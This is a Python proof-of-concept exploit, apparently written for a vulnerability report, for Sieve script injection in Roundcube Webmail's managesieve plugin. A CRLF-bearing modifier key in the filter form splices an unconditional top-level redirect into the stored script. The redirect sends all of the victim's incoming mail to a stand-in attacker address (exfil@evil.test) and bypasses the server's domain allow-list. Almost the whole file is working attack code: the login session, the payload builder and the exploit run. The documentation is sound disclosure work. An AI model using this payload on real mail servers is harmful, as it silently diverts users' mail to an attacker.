#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# Requirements: python3 (3.8+).  Third-party: requests  [pip install requests].  Everything else is stdlib.
"""
Roundcube Webmail -- Sieve script injection through the `set` action's modifier
KEYS (`_action_varmods[]`), which the ManageSieve serializer concatenates into
the generated script as ":<key> " with no validation.

    CWE-93 -> CWE-74 + CWE-863 (bypass of the server-side `managesieve_domains`
    allow-list that the normal form path enforces)

Self-contained PoC -- no imports from any other file.  Reproduces, end to end:

  [A]  ATTACK   a CR/LF-bearing modifier KEY closes the rule block, splices an
                unconditional top-level `redirect` into the script the mail
                server compiles, and comments out Roundcube's own tail;
  [B]  E2E      (optional) a delivered message is relayed to the attacker's
                address;
  [B'] E2E      (optional) that message is NOT delivered to the victim's local
                INBOX -- the INBOX UID set is UNCHANGED -- even though it does
                not match the rule's test (proof the injected statement ran
                unconditionally);
  [C]  CONTROL  the same `redirect` submitted through the ordinary form is
                rewritten by the server into the allow-listed domain
                -> proves the gate exists and was bypassed.

Verification status
  This file is the standalone form of the PoC that produced the recorded run
  quoted in REPORT.md section 10 (official Roundcube 1.7.4, nginx -> php-fpm ->
  ManageSieve -> Dovecot/pigeonhole -> LMTP).  The payload and every assertion
  are unchanged; the helper class that used to live in a separate lab module has
  been inlined so this file runs on its own.

Preconditions to reproduce
  1. `managesieve` is in $config['plugins'] and a ManageSieve backend is up.
  2. One valid mailbox account (--user-address / --password).
  3. Admin-side `managesieve_domains` allow-list (default assumes "lab.local").
  4. Shell access to the mail-server container for oracles A/C (--container /
     --sieve-file).
  5. Oracle B/B' need SMTP/IMAP reachability; a sink is optional (--sink-addr).

Footprint: the account's stored Sieve script is backed up first and restored
byte-for-byte at the end (an injected rule cannot be deleted through the web UI).

Usage
  python3 poc.py
  python3 poc.py --mail-test --sink-addr 0.0.0.0:2525
  python3 poc.py --url http://127.0.0.1:8083 --smtp-port 1028 --container rcprod2-mail
  python3 poc.py --help
"""
import argparse
import imaplib
import os
import re
import smtplib
import socket
import ssl
import subprocess
import sys
import tempfile
import threading
import time

import requests

try:
    requests.packages.urllib3.disable_warnings()          # noqa: E402
except Exception:
    pass


# --------------------------------------------------------------------------- #
#  web session
# --------------------------------------------------------------------------- #
class Webmail:
    def __init__(self, base, user, password):
        self.base = base.rstrip("/")
        self.user = user
        self.password = password
        self.s = requests.Session()
        self.s.verify = False
        self.token = None

    def _token_from(self, text):
        m = (re.search(r'"request_token":"([^"]+)"', text)
             or re.search(r'name="_token"\s+value="([^"]+)"', text))
        if m:
            self.token = m.group(1)
        return self.token

    def get(self, path, **kw):
        kw.setdefault("timeout", 30)
        r = self.s.get(self.base + path, **kw)
        self._token_from(r.text)
        return r

    def post(self, path, data=None, **kw):
        data = dict(data or {})
        if self.token:
            data.setdefault("_token", self.token)
        kw.setdefault("timeout", 30)
        r = self.s.post(self.base + path, data=data, **kw)
        self._token_from(r.text)
        return r

    def login(self):
        self.get("/")
        return self.post("/?_task=login", {
            "_token": self.token, "_task": "login", "_action": "login",
            "_timezone": "_default_", "_url": "",
            "_user": self.user, "_pass": self.password,
        }, allow_redirects=True)

    def logged_in(self):
        return '"task":"mail"' in self.get("/?_task=mail").text


# --------------------------------------------------------------------------- #
class Shell:
    def __init__(self, container):
        self.container = container

    def run(self, cmd):
        if not self.container:
            return ""
        return subprocess.run(["docker", "exec", self.container, "sh", "-c", cmd],
                              capture_output=True, text=True).stdout

    def read(self, path):
        return self.run(f"cat {path} 2>/dev/null")

    def write(self, path, content):
        tmp = f"/tmp/.poc18.{os.getpid()}.{int(time.time())}"
        here = tempfile.NamedTemporaryFile("w", delete=False)
        here.write(content)
        here.close()
        try:
            subprocess.run(["docker", "cp", here.name, f"{self.container}:{tmp}"],
                           check=True, capture_output=True)
            self.run(f"cp {tmp} {path}; rm -f {tmp}")
        finally:
            os.unlink(here.name)


# --------------------------------------------------------------------------- #
def send_raw(host, port, sender, recipient, raw):
    s = smtplib.SMTP(host, port, timeout=20)
    try:
        s.sendmail(sender, [recipient], raw)
    finally:
        try:
            s.quit()
        except Exception:
            pass


def _tls():
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    return ctx


def imap_uids(host, port, addr, pw, mailbox="INBOX"):
    """UID set of the mailbox (UID, not sequence number)."""
    M = imaplib.IMAP4(host, port)
    try:
        M.starttls(_tls())
    except Exception:
        pass
    M.login(addr, pw)
    try:
        typ, _ = M.select(mailbox, readonly=True)
        if typ != "OK":
            return set()
        typ, data = M.uid("search", None, "ALL")
        return set(data[0].split()) if data and data[0] else set()
    finally:
        try:
            M.logout()
        except Exception:
            pass


class SmtpSink(threading.Thread):
    daemon = True

    def __init__(self, host, port):
        super().__init__()
        self.lines = []
        self.srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self.srv.bind((host, port))
        self.srv.listen(5)
        self.srv.settimeout(1.0)
        self._stop = False

    def run(self):
        while not self._stop:
            try:
                conn, _ = self.srv.accept()
            except socket.timeout:
                continue
            except OSError:
                break
            with conn:
                conn.settimeout(3)
                conn.sendall(b"220 sink ESMTP\r\n")
                buf = b""
                while not self._stop:
                    try:
                        chunk = conn.recv(4096)
                    except socket.timeout:
                        break
                    if not chunk:
                        break
                    buf += chunk
                    for line in buf.split(b"\r\n")[:-1]:
                        t = line.decode("utf-8", "replace")
                        self.lines.append(t)
                        u = t.upper()
                        if u.startswith("DATA"):
                            conn.sendall(b"354 go\r\n")
                        elif u == "QUIT":
                            conn.sendall(b"221 bye\r\n")
                        elif t == ".":
                            conn.sendall(b"250 queued\r\n")
                        else:
                            conn.sendall(b"250 ok\r\n")
                    buf = buf.split(b"\r\n")[-1]

    def stop(self):
        self._stop = True
        try:
            self.srv.close()
        except Exception:
            pass


# --------------------------------------------------------------------------- #
def save_filter(web, fields):
    r = web.post("/?_task=settings&_action=plugin.managesieve-save", data=fields)
    m = re.search(r'display_message\("([^"]+)"', r.text)
    return r.status_code, (m.group(1) if m else "(no message)"), r.text


def delete_filter(web, fid):
    return web.post("/?_task=settings&_action=plugin.managesieve-action",
                    data={"_act": "delete", "_fid": fid})


def listed_fids(web):
    html = web.get("/?_task=settings&_action=plugin.managesieve").text
    return sorted(set(re.findall(r'"id":\s*(\d+)', html)))


def build_payload(evil):
    """Value of `_action_varmods[0][]` (an action OPTION NAME).

    fmt_action() emits:  'set ' + ':lower ' (the injected key) + '"n" "v"' + ';'
    so the key =
        lower "n" "v";\\r\\n}\\r\\nif true { redirect "EVIL"; stop; }\\r\\nif true { #
    yields
        set :lower "n" "v";
        }                                        <- injected: closes the rule block
        if true { redirect "EVIL"; stop; }       <- injected, TOP LEVEL, unconditional
        if true { #  "n" "v";                    <- injected; '#' eats Roundcube's tail
    }                                            <- the rule's own closing brace
    """
    return ('lower "n" "v";\r\n'
            '}\r\n'
            f'if true {{ redirect "{evil}"; stop; }}\r\n'
            'if true { #')


# --------------------------------------------------------------------------- #
def main():
    ap = argparse.ArgumentParser(description=__doc__,
                                 formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--url", default=os.environ.get("RC_WEB", "http://127.0.0.1:8080"))
    ap.add_argument("--user-address", default="mallory@lab.local")
    ap.add_argument("--password", default="Mallory123!")
    ap.add_argument("--container", default="rclab-mail")
    ap.add_argument("--sieve-file", default="")
    ap.add_argument("--dovecot-log", default="/var/log/dovecot.log")
    ap.add_argument("--evil", default="exfil@evil.test")
    ap.add_argument("--allow-domain", default="lab.local")
    ap.add_argument("--mail-test", action="store_true")
    ap.add_argument("--smtp-host", default=os.environ.get("RC_SMTP_HOST", "127.0.0.1"))
    ap.add_argument("--smtp-port", type=int, default=int(os.environ.get("RC_SMTP_PORT", "1025")))
    ap.add_argument("--imap-host", default=os.environ.get("RC_IMAP_HOST", "127.0.0.1"))
    ap.add_argument("--imap-port", type=int, default=int(os.environ.get("RC_IMAP_PORT", "1143")))
    ap.add_argument("--sink-addr", default="0.0.0.0:2525")
    ap.add_argument("--keep", action="store_true")
    args = ap.parse_args()

    uniq = str(int(time.time()))
    if not args.sieve_file:
        local, domain = args.user_address.split("@", 1)
        args.sieve_file = f"/var/vmail/{domain}/{local}/sieve/roundcube.sieve"
    sh = Shell(args.container)
    web = Webmail(args.url, args.user_address, args.password)

    print(f"[*] target             : {args.url}  as {args.user_address}")
    print(f"[*] stored script      : {args.container}:{args.sieve_file}")
    print(f"[*] payload redirects to: {args.evil}")
    print(f"[*] run id             : {uniq}\n")

    web.login()
    if not web.logged_in():
        print("[!] login failed -- check --user-address/--password/--url")
        return 2
    print("[0] authenticated")

    original = sh.read(args.sieve_file)
    if args.container and not original:
        print(f"[!] could not read {args.sieve_file} in {args.container!r}; "
              f"pass --sieve-file/--container.  Continuing with A/C only.")
    backup = tempfile.NamedTemporaryFile("w", suffix=".sieve", delete=False)
    backup.write(original)
    backup.close()
    print(f"[0] backed up stored script ({len(original)} bytes) -> {backup.name}")
    print(f"[0] script before: {original.strip()!r}\n")

    payload = build_payload(args.evil)
    res = {"ctl": False, "injected": False, "evil": False}

    try:
        # ------------------------------------------------------- C. control ----
        code, msg, _ = save_filter(web, {
            "_name": "ctl-" + uniq, "_fid": "", "_join": "", "_enabled": "1",
            "_header[0]": "Subject", "_rule_op[0]": "contains", "_rule_target[0]": "ctrl",
            "_action_type[0]": "redirect", "_action_target[0]": "x",
            "_action_target_domain[0]": "evil.test",
        })
        ctl = sh.read(args.sieve_file)
        res["ctl"] = (f"x@{args.allow_domain}" in ctl) and ("evil.test" not in ctl)
        print(f"[C] CONTROL redirect via the form -> {msg!r}")
        for l in ctl.splitlines():
            print("    |", l)
        print(f"    server-side domain gate rewrote it to the allow-list: {res['ctl']}")
        print(f"    (if False the deployment has no managesieve_domains restriction; "
              f"the injection claim is unaffected)")
        for fid in listed_fids(web):
            delete_filter(web, fid)

        # -------------------------------------------------------- A. attack ----
        code, msg, _ = save_filter(web, {
            "_name": "varmods-" + uniq, "_fid": "", "_join": "", "_enabled": "1",
            "_header[0]": "Subject", "_rule_op[0]": "contains", "_rule_target[0]": "nomatch",
            "_action_type[0]": "set", "_action_varname[0]": "n", "_action_varvalue[0]": "v",
            "_action_varmods[0][]": payload,
        })
        script = sh.read(args.sieve_file)
        res["injected"] = f'redirect "{args.evil}";' in script and "if true { #" in script
        res["evil"] = args.evil in script
        print(f"\n[A] ATTACK (_action_varmods[] carries CRLF) -> {msg!r}")
        print(f"    _action_varmods[0][] = {payload!r}")
        print("    ---- stored Sieve script (this is what pigeonhole compiles) ----")
        for l in script.splitlines():
            print("    |", l)
        print(f"    injected top-level statement present : {res['injected']}")

        # ------------------------------------------------------ B / B'. e2e ----
        relayed, local_ok = None, None
        if args.mail_test:
            sink = None
            if args.sink_addr != "off":
                h, _, p = args.sink_addr.partition(":")
                sink = SmtpSink(h or "0.0.0.0", int(p or 2525))
                sink.start()
                print(f"\n[B] SMTP sink listening on {args.sink_addr} "
                      f"(point the MTA transport for '{args.evil.split('@')[-1]}' at it)")

            before = imap_uids(args.imap_host, args.imap_port,
                               args.user_address, args.password)
            subj = f"poc18-{uniq}"            # deliberately does NOT match the rule test
            raw = (f"From: attacker@evil.test\r\nTo: {args.user_address}\r\n"
                   f"Subject: {subj}\r\nMIME-Version: 1.0\r\n"
                   f"Content-Type: text/plain\r\n\r\nboom\r\n")
            send_raw(args.smtp_host, args.smtp_port, args.user_address,
                     args.user_address, raw)
            time.sleep(6)
            after = imap_uids(args.imap_host, args.imap_port,
                              args.user_address, args.password)

            log = sh.run(f"grep -a 'redirect action' {args.dovecot_log} 2>/dev/null | tail -3")
            rcpts = []
            if sink:
                sink.stop()
                rcpts = [l for l in sink.lines if l.upper().startswith("RCPT TO")]
            relayed = bool(rcpts) or (args.evil in log)
            local_ok = not (after - before)
            print("[B] dovecot/pigeonhole log ('redirect action'):")
            for l in log.strip().splitlines():
                print("    ", l)
            print(f"[B] SMTP sink RCPT TO seen : {rcpts}")
            print(f"[B'] victim local INBOX UID delta: {sorted(after - before)} "
                  f"(expected [] : redirect+stop ran on a NON-matching message)")

        # --------------------------------------------------------- verdict ----
        print("\n" + "=" * 76)
        print(f"  A  injected line in STORED script          : {'YES' if res['injected'] else 'no'}")
        print(f"     (contains the attacker redirect         : {'YES' if res['evil'] else 'no'})")
        print(f"  C  form redirect forced to allow-list      : {'YES' if res['ctl'] else 'no'}")
        if args.mail_test:
            print(f"  B  mail relayed to {args.evil:<22}: {'YES' if relayed else 'no'}")
            print(f"  B' mail NOT delivered locally              : "
                  f"{'YES' if local_ok else 'no'}")
        print("=" * 76)
        ok = res["injected"] and res["evil"]
        print("VERDICT:", "SIEVE SCRIPT INJECTION PROVEN" if ok
              else "not reproduced -- check the preconditions")
        return 0 if ok else 1

    finally:
        if not args.keep:
            for fid in listed_fids(web):
                try:
                    delete_filter(web, fid)
                except Exception:
                    pass
            if original or args.container:
                sh.write(args.sieve_file, original)
            now = sh.read(args.sieve_file)
            print(f"\n[*] restored stored script ({len(now)} bytes); "
                  f"attacker marker still present: {args.evil in now}")
        os.unlink(backup.name)


if __name__ == "__main__":
    sys.exit(main())
